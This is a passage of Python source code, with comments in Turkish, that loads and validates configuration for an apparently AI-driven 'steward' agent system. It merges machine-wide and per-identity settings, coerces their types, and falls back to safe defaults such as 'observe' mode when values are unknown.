    if sid == "default":
        sources = [(base, {"sid"})]
    else:
        own = (s.get("stewards") or {}).get(sid)
        if not isinstance(own, dict):
            own = {}
        # önce makine geneli (yalnız `steward` bloğundan), sonra kimliğin kendi bloğu (makine geneli, sid, brain_name yok sayılır)
        sources = [(base, {f.name for f in dataclasses.fields(Config)} - set(MACHINE_KEYS)),
                   (own, set(MACHINE_KEYS) | {"sid", "brain_name"})]
    for raw, skip in sources:
        for f in dataclasses.fields(Config):
            if f.name == "history_warn_at" or f.name in skip or f.name not in raw:
                continue
            val = raw[f.name]
            try:
                if f.type == "bool" or isinstance(getattr(cfg, f.name), bool):
                    setattr(cfg, f.name, str(val).strip().lower() in ("on", "1", "true", "yes", "evet"))
                elif isinstance(getattr(cfg, f.name), int):
                    setattr(cfg, f.name, max(0, int(str(val).strip())))
                elif isinstance(getattr(cfg, f.name), float):
                    setattr(cfg, f.name, max(0.0, float(str(val).strip())))
                else:
                    setattr(cfg, f.name, str(val).strip())
            except (TypeError, ValueError):
                continue
    try:
        cfg.history_warn_at = max(100, int(s.get("history_warn_at") or Config.history_warn_at))
    except (TypeError, ValueError, OverflowError):     # sonsuz değer: varsayılan kalır
        pass
    if cfg.lang not in ("tr", "en"):
        cfg.lang = "tr"
    cfg.ask_gate = cfg.ask_gate.lower() if cfg.ask_gate.lower() in ("shadow", "on") else "off"     # bilinmeyen = kapalı
    if cfg.mode not in MODES:      # bilinmeyen kip = en güvenlisi (hiçbir şeye dokunma)
        cfg.mode = "observe"
    cfg.summary_hour = min(23, cfg.summary_hour)
    if cfg.role not in ROLES or sid == "default":      # bilinmeyen rol = sıradan değnekçi; default ASLA reviewer değil
        cfg.role = "steward"
    if cfg.role == "generic":
        # generic: proje ANA oturumu Sonnet medium (faz alanları default dışı kimlikte zaten yalnız kendi bloğundan gelir;
        # boşsa doldurulur, sahibin kimlik bloğuna açıkça yazdığı değer geçer).
        from .steward import GENERIC_EFFORT, GENERIC_MODEL
        for key, val in (("planning_model", GENERIC_MODEL), ("planned_model", GENERIC_MODEL),
                         ("planning_effort", GENERIC_EFFORT), ("planned_effort", GENERIC_EFFORT)):
            if not getattr(cfg, key):
                setattr(cfg, key, val)
    cfg.review_timeout_minutes = max(1, cfg.review_timeout_minutes)
    cfg.review_window_hours = max(1, min(8760, cfg.review_window_hours))     # 1 saat .. 1 yıl
    if cfg.tick_seconds < 15:
        cfg.tick_seconds = 15
    if sid != "default":
        cfg.brain_name = brain_name_for(sid)
    elif not cfg.brain_name:
        cfg.brain_name = "degnekci"      # ayar YOK/boş = varsayılan ad
    # ayar VAR ama GEÇERSİZ (ör. '-' içeren): YANLIŞ beyni (canlı `degnekci`) açıp/kapatmamak için varsayılana DÜŞÜLMEZ;
    # ham ad kalır, `brain_start`/`brain_stop` `sw.brain_name_valid` ile açık hata verir.
    return cfg
